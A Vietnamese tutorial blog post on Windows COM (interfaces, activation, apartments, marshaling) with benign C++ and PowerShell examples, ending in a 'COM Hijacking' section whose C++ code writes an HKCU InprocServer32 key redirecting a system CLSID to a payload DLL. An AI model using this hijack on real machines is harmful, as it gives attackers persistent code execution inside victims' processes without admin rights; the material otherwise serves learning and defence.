---
layout: blog
title: "COM - Component Object Model"
description: ""
date: 2026-12-17
author: Kaiversus
difficulty: Intermediate
---

## Overview

Windows cài sẵn hàng ngàn chức năng nằm rải rác trong các file DLL và EXE của hệ thống, được viết bởi nhiều tác giả và nhiều ngôn ngữ lập trình khác nhau. Để các chương trình (từ C++, C# đến Python) có thể gọi trực tiếp những tính năng này mà không phụ thuộc vào compiler hay ngôn ngữ nguồn, Microsoft tạo ra `COM (Component Object Model)` - một chuẩn [[ABI::Application Binary Interface: quy ước giao tiếp ở mức mã máy (binary), đảm bảo các module biên dịch từ những ngôn ngữ khác nhau vẫn gọi được hàm của nhau]] hoạt động độc lập với ngôn ngữ lập trình.

<img src="/assets/images/blogs/com/img_01.png" alt="img_01.png" style="width: 100%;">

Thay vì cho phép `client` chạm trực tiếp vào cấu trúc dữ liệu bên trong một đối tượng, COM đóng gói mỗi chức năng thành một `COM Object` và chỉ cung cấp quyền truy cập thông qua các `interface`. Mỗi `interface` thực chất là một con trỏ (`interface pointer`) trỏ tới `vtable` (bảng địa chỉ hàm ảo), trong đó 3 ô đầu tiên luôn cố định là `QueryInterface`, `AddRef` và `Release` của `IUnknown`. Miễn là `client` và `server` tuân thủ đúng bố cục `vtable` này ở mức nhị phân, chúng có thể tương tác với nhau bất kể ngôn ngữ triển khai.

Vì hệ thống có hàng ngàn `COM Object` và `interface` khác nhau, COM định danh từng loại bằng một mã [[GUID::Globally Unique Identifier]] 128-bit (ví dụ `{00021401-0000-0000-C000-000000000046}`): mỗi loại object có một [[CLSID::Class Identifier: mã GUID 128-bit định danh duy nhất một COM class trong Windows Registry]], và mỗi `interface` có một [[IID::Interface Identifier: mã GUID 128-bit định danh duy nhất một interface (hợp đồng các hàm và thứ tự trong vtable)]].

Khi cần sử dụng một tính năng, `client` chỉ cần truyền `CLSID` và `IID` vào hàm [[CoCreateInstance::API của ole32.dll dùng để tìm kiếm, kích hoạt COM server theo CLSID và trả về interface pointer ứng với IID yêu cầu]] của **COM Runtime** (`ole32.dll`, chuyển tiếp xuống `combase.dll`). Từ đây, COM Runtime tự tra Registry tại `HKCR\CLSID\{GUID}` để tìm file thực thi tương ứng, khởi tạo object rồi trả về `interface pointer` cho `client`.

<img src="/assets/images/blogs/com/img_02.png" alt="img_02.png" style="width: 100%;">

Tùy vào cấu hình trong Registry, `COM Server` có thể chạy dưới dạng `in-process server` (nạp file DLL trực tiếp vào `client` process qua khóa `InprocServer32`) hoặc `out-of-process server` (khởi động file EXE ở một process tách biệt qua khóa `LocalServer32`). Dù nằm ở đâu, phía `client` vẫn gọi hàm qua `interface pointer` một cách đồng nhất, vì mọi cơ chế cross-process transport (nếu có) đều được COM tự động xử lý ở tầng dưới.

## COM Main components

Bảng dưới đây tóm tắt vai trò của 5 thành phần chính tham gia vào một phiên làm việc COM:

| Component | Role | Action |
| --- | --- | --- |
| **Client** | Chương trình chủ động xin và điều khiển `COM Object` | Gọi `CoInitializeEx` để đăng ký `apartment`, gọi `CoCreateInstance` với `CLSID` và `IID`, giữ `interface pointer` rồi gọi `Release` khi xong việc. |
| **COM Runtime** | Bộ máy điều phối `activation`, `apartment` và `marshaling` | `ole32` tra Registry, nạp DLL hoặc nhờ `COM SCM` khởi động EXE, dựng `proxy`/`stub` khi cần và điều phối lời gọi xuyên ranh giới. |
| **Registry** | Ánh xạ `CLSID` sang file `server` trên đĩa | `HKCR\CLSID\{GUID}\InprocServer32` chứa đường dẫn DLL; `\LocalServer32` chứa đường dẫn EXE. |
| **COM Server** | DLL nằm trong `client` process hoặc EXE nằm ở process riêng, chứa code thật | `Server` giữ business logic và dựng `vtable` cho từng `interface` mà object hỗ trợ. |
| **Proxy & Stub** | Cặp `marshal` / `unmarshal` cho lời gọi cross-process | `Proxy` nhận lời gọi ở phía `client`, `marshal` tham số gửi qua `RPC`; `Stub` nhận và `unmarshal` ở phía `server`, gọi hàm thật rồi trả kết quả về. |

<img src="/assets/images/blogs/com/img_04.png" alt="img_04.png" style="width: 100%;">

---

### Apartment (STA / MTA)

Vì nhiều thread có thể cùng muốn gọi vào một `COM Object`, COM đặt ra khái niệm **Apartment** (quy ước đồng bộ hóa thread) ngay khi gọi `CoInitializeEx(nullptr, dwCoInit)` để quyết định thread nào được phép thực thi method trên object và lời gọi đó **chạy ngay** hay **phải xếp hàng**.

- **STA (Single-Threaded Apartment,** `COINIT_APARTMENTTHREADED`**):** Thường dùng cho chương trình có UI. Mọi lời gọi vào object đều xếp hàng thông qua `message queue` ([[GetMessage / DispatchMessage::Cặp Win32 API lấy thông điệp từ message queue của thread và phân phối tới Window Procedure để xử lý tuần tự]]) của đúng một owner thread duy nhất. Mọi lời gọi xuyên `apartment` đi vào STA bắt buộc phải `marshal` qua `message queue` này.
    
- **MTA (Multi-Threaded Apartment,** `COINIT_MULTITHREADED`**):** Thường dùng cho chương trình chạy nền không có UI. Thread gia nhập vào thread pool chung của `RPC runtime` và không cần `message loop` (`GetMessage` / `DispatchMessage`); nhiều thread có thể gọi vào object cùng lúc nên bản thân object phải tự đảm bảo `thread-safe`.
    

## Anatomy of the mechanism

### Object, Interface và ba hàm IUnknown

<img src="/assets/images/blogs/com/img_05.png" alt="img_05.png" style="width: 100%;">

Một `COM Object` không được cấp phát trực tiếp bằng `new` từ phía `client` mà được tạo thông qua [[IClassFactory::CreateInstance::Method của class factory dùng để cấp phát vùng nhớ cho COM Object, đặt refCount = 1 và trả về interface pointer đầu tiên]]. Khi object được tạo, `reference count` (`refCount`) của nó được khởi tạo bằng `1` cho `interface pointer` đầu tiên sắp cấp.

Điểm quan trọng cần nhớ là thứ `client` nhận được không phải bản sao của object, mà là một `interface pointer` (`pInterface`) trỏ tới `vtable` sắp xếp theo đúng `IID` đã xin. Mọi lời gọi method sau đó đều đi theo đúng một đường: `pInterface → lpVtbl → Method()`.

Vì một object có thể hỗ trợ nhiều `interface` khác nhau, mọi `interface` đều phải kế thừa `IUnknown` với 3 method nền tảng nằm ở 3 ô đầu `vtable`:

- **[[QueryInterface::IUnknown::QueryInterface(riid, ppvObject): hỏi xem cùng COM Object hiện tại có hỗ trợ thêm interface ứng với riid không; nếu có, trả về interface pointer mới và tự động tăng refCount]]**: Xin thêm một `interface` khác trên cùng object hiện tại.
    
- **[[AddRef::IUnknown::AddRef(): tăng reference count của object lên 1 khi có thêm một biến/module giữ bản sao interface pointer]]**: Đăng ký thêm một quyền sở hữu.
    
- **[[Release::IUnknown::Release(): giảm reference count đi 1; khi refCount về 0, destructor của object chạy ngay lập tức và giải phóng bộ nhớ]]**: Trả lại quyền sở hữu khi dùng xong.
    

> **Tóm tắt luồng vòng đời:** `CoInitializeEx` → `CoCreateInstance` (`refCount = 1`) → `QueryInterface` xin thêm `interface` (`refCount` tăng) → gọi method qua `vtable` → `Release` từng `interface pointer` sở hữu → `CoUninitialize`.

---

### Activation: Cách COM tìm và khởi tạo Object

<img src="/assets/images/blogs/com/img_06.png" alt="img_06.png" style="width: 100%;">

Khi `client` gọi `CoCreateInstance(rclsid, pUnkOuter, dwClsContext, riid, ppv)`, quá trình `activation` diễn ra theo hai nhánh tùy thuộc vào thông tin mà `ole32.dll` đọc được tại khóa `HKCR\CLSID\{...}` trong Registry:

1. **Nhánh In-process (**`InprocServer32`**):** Nếu object nằm trong một file DLL, `ole32` nạp trực tiếp DLL đó vào process của `client`, rồi gọi hàm [[DllGetClassObject::Hàm export chuẩn của COM DLL, trả về IClassFactory để COM Runtime tạo object]] để lấy `class factory`. Sau đó `IClassFactory::CreateInstance` tạo object và trả về `interface pointer`. Vì chạy chung process, mọi lời gọi method sau đó nhảy thẳng vào `vtable` thật mà không cần `RPC`.
    
2. **Nhánh Out-of-process (**`LocalServer32`**):** Nếu object nằm trong một file EXE riêng, `ole32` liên hệ với **COM Service Control Manager (SCM)** để khởi động EXE `server` (nếu chưa chạy) và dựng kênh `RPC` để lấy `class factory`. Sau khi factory tạo object ở process `server`, `client` sẽ nhận về `interface pointer` trỏ tới `proxy` thay vì `vtable` trực tiếp.
    

> **Tóm tắt luồng Activation:** `CoInitializeEx` → `CoCreateInstance` (hoặc `CLSIDFromProgID` rồi `CoCreateInstance`) → `ole32` đọc `HKCR\CLSID` → **Nhánh DLL**: nạp DLL & gọi `DllGetClassObject` / **Nhánh EXE**: `SCM` kích hoạt & dựng `RPC` → `IClassFactory::CreateInstance` → trả về `interface pointer` với `refCount = 1`.

---

### Thực hành C++: Tạo file shortcut bằng COM

Đoạn code dưới đây minh họa trọn vẹn một chu trình làm việc với COM: xin `ShellLink` object (nằm trong `shell32.dll`), cấu hình đường dẫn đích, sau đó dùng `QueryInterface` để xin thêm `interface` ghi file và lưu thành file `.lnk` trên đĩa.

```cpp
#include <windows.h>
#include <objbase.h>
#include <shobjidl.h>
#include <stdio.h>

int main() {
    // 1. Khởi tạo COM library cho thread hiện tại theo mô hình STA (COINIT_APARTMENTTHREADED).
    //    Bắt buộc phải gọi trước bất kỳ hàm COM API nào khác trên thread này.
    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    if (FAILED(hr)) { printf("init failed 0x%08lX\n", hr); return 1; }

    // 2. Tạo COM Object theo CLSID_ShellLink và xin interface đầu tiên (IID_IShellLinkW).
    //    CLSCTX_INPROC_SERVER ép COM Runtime chỉ dùng nhánh DLL (shell32.dll), không qua RPC.
    //    Thành công: trả về interface pointer `link` trỏ tới vtable, refCount = 1.
    IShellLinkW* link = nullptr;
    hr = CoCreateInstance(CLSID_ShellLink, nullptr, CLSCTX_INPROC_SERVER,
                          IID_IShellLinkW, (void**)&link);
    if (FAILED(hr) || !link) { printf("create failed 0x%08lX\n", hr); CoUninitialize(); return 1; }

    // Gọi các method của IShellLinkW thông qua vtable để cấu hình thuộc tính shortcut:
    link->SetPath(L"C:\\Windows\\System32\\notepad.exe"); // Đường dẫn file thực thi đích
    link->SetArguments(L"");                              // Tham số dòng lệnh truyền vào (trống)
    link->SetDescription(L"COM lab shortcut");            // Mô tả (tooltip) của shortcut
    link->SetShowCmd(SW_SHOWNORMAL);                      // Trạng thái cửa sổ khi mở (bình thường)

    // 3. Dùng QueryInterface trên chính object đó để xin thêm interface IPersistFile (hỗ trợ lưu file).
    //    IShellLinkW không có hàm Save(), quyền này nằm ở IPersistFile.
    //    Thành công: `file` trỏ tới vtable của IPersistFile, refCount tăng từ 1 -> 2.
    IPersistFile* file = nullptr;
    hr = link->QueryInterface(IID_IPersistFile, (void**)&file);
    if (SUCCEEDED(hr) && file) {
        // IPersistFile::Save(pszFileName, fRemember): lưu shortcut ra đĩa (TRUE = ghi nhớ đường dẫn vừa lưu).
        // Nếu đường dẫn không hợp lệ, hàm trả về mã lỗi HRESULT chứ không crash.
        hr = file->Save(L"C:\\Lab\\notepad.lnk", TRUE);
        file->Release(); // Trả quyền sở hữu IPersistFile (refCount: 2 -> 1)
    }

    // 4. Trả quyền sở hữu IShellLinkW (refCount: 1 -> 0, destructor chạy và giải phóng object)
    link->Release();
    // Đóng COM library trên thread hiện tại, giải phóng tài nguyên runtime đã cấp phát ở bước 1.
    CoUninitialize();
    printf("Save hr=0x%08lX\n", hr);
    return SUCCEEDED(hr) ? 0 : 2;
}
```

Tóm lại, qua đoạn code trên có 3 nguyên tắc cốt lõi khi gọi COM API:

- **Khởi tạo & dọn dẹp theo cặp:** Mọi thread gọi [[CoInitializeEx::CoInitializeEx(pvReserved, dwCoInit): khởi tạo COM library và đăng ký apartment (STA hoặc MTA) cho thread hiện tại]] khi bắt đầu thì phải gọi [[CoUninitialize::CoUninitialize(): đóng COM library trên thread hiện tại và giải phóng tài nguyên COM runtime khi kết thúc]] ở cuối.
    
- **Một object, nhiều** `interface`**:** `IShellLinkW` chỉ chứa các method cấu hình thuộc tính shortcut (`SetPath`, `SetArguments`...), còn khả năng lưu xuống đĩa nằm ở `IPersistFile`. `QueryInterface` giúp chuyển góc nhìn sang `interface` mới trên **cùng một object**.
    
- **Cân bằng** `Release()`**:** Ta nắm giữ 2 `interface pointer` (`link` và `file`) nên phải gọi `Release()` đúng 2 lần để `refCount` về `0`, tránh memory leak.
    

---

### Marshaling, RPC và Proxy/Stub

Khi `client` và `server` không nằm chung `address space` (như `out-of-process server` ở `LocalServer32`), hoặc khi lời gọi đi xuyên qua ranh giới `apartment` (ví dụ từ MTA gọi sang STA), `client` không thể nhảy trực tiếp vào `vtable` của object thật.

Thay vào đó, COM dựng lên một cặp [[proxy::Object "đóng thế" nằm bên trong client process, mang cùng vtable với interface thật để nhận lời gọi và marshal tham số gửi đi]] ở phía `client` và [[stub::Thành phần nằm bên trong server process, nhận gói tin, unmarshal thành tham số đúng kiểu, rồi mới gọi vào hàm thật]] ở phía `server`. Khi `client` gọi method trên `proxy`, tham số sẽ được [[marshal::Quá trình serialize tham số thành chuỗi byte theo chuẩn NDR (Network Data Representation) để gửi qua ranh giới process (hoặc ranh giới apartment), rồi deserialize ở đầu bên kia]] thành chuỗi byte theo chuẩn [[NDR::Network Data Representation]], rồi vận chuyển qua kênh [[RPC / LRPC::Kênh giao tiếp liên process (IPC) do nhân Windows làm trung gian để vận chuyển gói byte giữa proxy và stub khi client và server không chung address space.]] để `stub` `unmarshal`, gọi hàm thật rồi `marshal` kết quả cùng `HRESULT` trả về cho `client`.

<img src="/assets/images/blogs/com/img_06_1.png" alt="img_06_1.png" style="width: 100%;">

Quá trình một lời gọi đi qua ranh giới process diễn ra theo 6 bước tuần tự từ `client` sang `server` rồi quay ngược lại:

1. **Gọi qua** `proxy`**:** `Client` viết code gọi hàm như bình thường, nhưng thứ đứng sau `vtable` ở phía `client` là `proxy` chứ không phải object thật.
    
2. **Đóng gói (**`marshal`**):** `Proxy` duyệt từng tham số theo mô tả kiểu và chép vào gói `NDR` (số nguyên chép nguyên vẹn, chuỗi kèm độ dài, mảng kèm số phần tử), nên chi phí xử lý tỉ lệ thuận với dung lượng dữ liệu.
    
3. **Vận chuyển (**`LRPC`**):** Gói dữ liệu đi qua kênh `LRPC` nội bộ tới `server` process đã đăng ký `RPC` endpoint.
    
4. **Mở gói (**`unmarshal`**):** `Stub` cấp phát vùng nhớ trong `server` process, dựng lại đúng hình dạng tham số rồi mới gọi vào hàm thật.
    
5. **Thực thi thật:** Logic chạy ngay trong `server` process với quyền hạn và `context` của `server`. Đây chính là điểm mà `operator` có thể mượn process đích để thực thi tác vụ thay mình.
    
6. **Chiều về:** Kết quả và mã `HRESULT` được `stub` `marshal` ngược về `proxy`; nếu hàm thật thất bại, `client` nhận đúng mã lỗi đó ngay tại dòng gọi ban đầu.
    

> **Tóm tắt luồng Marshaling:** `Client` gọi `proxy` → `marshal` `NDR` → `LRPC`/`RPC` → `stub` `unmarshal` → hàm thật chạy trong `server` process (trên `thread` theo `apartment`) → `marshal` kết quả và `HRESULT` về `client`.

Đoạn PowerShell dưới đây minh họa việc tạo một `COM Object` chạy ở process riêng (`out-of-process server`) và gọi `ShellExecute` để process đích tự khởi chạy `calc.exe`:

```powershell
$ErrorActionPreference = "Stop"

# 1. Dịch ProgID "Shell.Application" sang CLSID và gọi CoCreateInstance để kích hoạt local server;
#    ole32.dll khởi động/kết nối server process (explorer.exe) và trả về proxy cho client.
$shell = New-Object -ComObject Shell.Application

# 2. Gọi method qua proxy: 5 tham số được marshal thành gói NDR và gửi qua LRPC sang server.
#    Stub phía server unmarshal rồi gọi ShellExecute thật để mở calc.exe bằng quyền của server process.
$shell.ShellExecute("calc.exe", "", "C:\Lab", "open", 1)
Write-Host "ShellExecute dispatched through COM"

# 3. Tương đương IUnknown::Release() trong C++: giải phóng proxy và giảm refCount ngay lập tức
#    thay vì chờ .NET Garbage Collector dọn dẹp.
[void][System.Runtime.InteropServices.Marshal]::ReleaseComObject($shell)
```

Cửa sổ `calc.exe` bật lên là bằng chứng cho thấy lệnh thực thi đã diễn ra bên trong `server` process (thường là `explorer.exe`) chứ không phải bên trong PowerShell. Hàm [[Marshal::ReleaseComObject::API của .NET System.Runtime.InteropServices.Marshal dùng để giảm reference count của Runtime Callable Wrapper (RCW) và giải phóng COM proxy ngay lập tức]] giúp đóng quyền sở hữu `proxy` chủ động như khi gọi `Release()` trong C++.

---

### Operator abuse (COM Hijacking)

<img src="/assets/images/blogs/com/img_07.png" alt="img_07.png" style="width: 100%;">

Trong Windows, `HKCR` (`HKEY_CLASSES_ROOT`) không phải là một nhánh Registry độc lập mà là `merged view` (gộp chung) giữa cấu hình toàn máy (`HKLM\Software\Classes`) và cấu hình của người dùng hiện tại (`HKCU\Software\Classes`). Khi tra cứu một `CLSID`, **nhánh** `HKCU` **luôn được ưu tiên đọc trước** `HKLM` (một thiết kế có chủ đích để mỗi tài khoản có thể tự tùy biến COM).

`Operator` lợi dụng chính cơ chế này để thực hiện **COM Hijacking** mà không cần quyền Administrator:

1. **Yêu cầu bình thường:** Chương trình mục tiêu (`client`) yêu cầu `CoCreateInstance` với một `CLSID` hợp lệ của hệ thống hoặc của hãng thứ ba như mọi khi.
    
2. **Đọc nhánh người dùng trước:** Khi `ole32.dll` tra `HKCR\CLSID\{GUID}`, nó tìm thấy khóa ghi đè nằm trong `HKCU\Software\Classes\CLSID\{GUID}` trước khi kịp đọc tới khóa gốc ở `HKLM`.
    
3. **Nạp DLL giả mạo:** `ole32.dll` tin tưởng đường dẫn trong `InprocServer32` vừa đọc được và nạp thẳng file DLL đó vào bộ nhớ mà không kiểm tra xem ai là người ghi khóa Registry này.
    
4. **Chạy cùng process:** Vì là `in-process server`, DLL của `operator` được nạp trực tiếp vào `client` process và kế thừa toàn bộ quyền hạn (file, mạng, bộ nhớ) của process đó.
    
5. **Đảm bảo tính ổn định (**`COM Proxying`**):** Để chương trình gốc không bị crash ngay lần gọi đầu, DLL giả mạo bắt buộc phải export hàm `DllGetClassObject` đúng chuẩn và forward các lời gọi `interface` sang object gốc thật.
    

> **Tóm tắt luồng Automation & Hijack:**
> 
> - **Automation:** [[CLSIDFromProgID::Win32/COM API ánh xạ một chuỗi ProgID dễ đọc (ví dụ "Shell.Application") sang mã CLSID 128-bit tương ứng trong Registry]] → `CoCreateInstance` ([[IDispatch::Interface chuẩn của COM Automation cho phép gọi method/property động theo tên tại runtime thông qua GetIDsOfNames và Invoke]]) → `GetIDsOfNames` → `Invoke`.
>     
> - **Hijack:** Ghi `HKCU\Software\Classes\CLSID\{GUID}\InprocServer32` → `client` gốc kích hoạt `CLSID` → DLL của `operator` được nạp vào process gốc → `DllGetClassObject` giả trả về `class factory` và forward sang object thật.
>     

Đoạn code C++ dưới đây minh họa thao tác ghi khóa Registry vào `HKCU` để chiếm quyền kích hoạt của `CLSID` `{00021401-0000-0000-C000-000000000046}`:

```cpp
#include <windows.h>
#include <stdio.h>

int main() {
    const wchar_t* subkey = L"Software\\Classes\\CLSID\\{00021401-0000-0000-C000-000000000046}\\InprocServer32";
    const wchar_t* dllPath = L"C:\\Lab\\payload.dll";
    HKEY h = nullptr;

    // 1. Mở hoặc tạo mới subkey dưới HKEY_CURRENT_USER (không cần quyền Admin).
    //    REG_OPTION_NON_VOLATILE lưu khóa bền vững trên đĩa qua các lần reboot.
    LONG rc = RegCreateKeyExW(HKEY_CURRENT_USER, subkey, 0, nullptr,
                              REG_OPTION_NON_VOLATILE, KEY_WRITE, nullptr, &h, nullptr);
    if (rc != ERROR_SUCCESS) { printf("RegCreateKeyExW failed %ld\n", rc); return 1; }

    // 2. Ghi đường dẫn payload.dll vào giá trị mặc định (Default / lpValueName = nullptr) của InprocServer32.
    rc = RegSetValueExW(h, nullptr, 0, REG_SZ,
                        (const BYTE*)dllPath, (DWORD)((wcslen(dllPath) + 1) * sizeof(wchar_t)));

    // 3. Khai báo ThreadingModel = "Apartment" (STA) để COM Runtime biết cách đồng bộ hóa thread khi nạp DLL.
    if (rc == ERROR_SUCCESS) {
        rc = RegSetValueExW(h, L"ThreadingModel", 0, REG_SZ,
                            (const BYTE*)L"Apartment", (DWORD)((wcslen(L"Apartment") + 1) * sizeof(wchar_t)));
    }

    // 4. Đóng handle Registry sau khi ghi xong.
    RegCloseKey(h);
    printf("hijack write rc=%ld\n", rc);
    return rc == ERROR_SUCCESS ? 0 : 2;
}
```

Trong đoạn code trên, bộ 3 Win32 Registry API đảm nhiệm việc cài đặt khóa hijack: [[RegCreateKeyExW::Win32 API mở một Registry key có sẵn hoặc tạo mới nếu chưa tồn tại và trả về HKEY handle]], [[RegSetValueExW::Win32 API ghi dữ liệu (như chuỗi REG_SZ) vào một value cụ thể bên trong Registry key đang mở]] (trong đó giá trị `Default` là đường dẫn DLL, còn `ThreadingModel` báo cho COM Runtime biết `apartment` model của DLL), và [[RegCloseKey::Win32 API đóng handle Registry key đang mở để giải phóng tài nguyên hệ thống]].

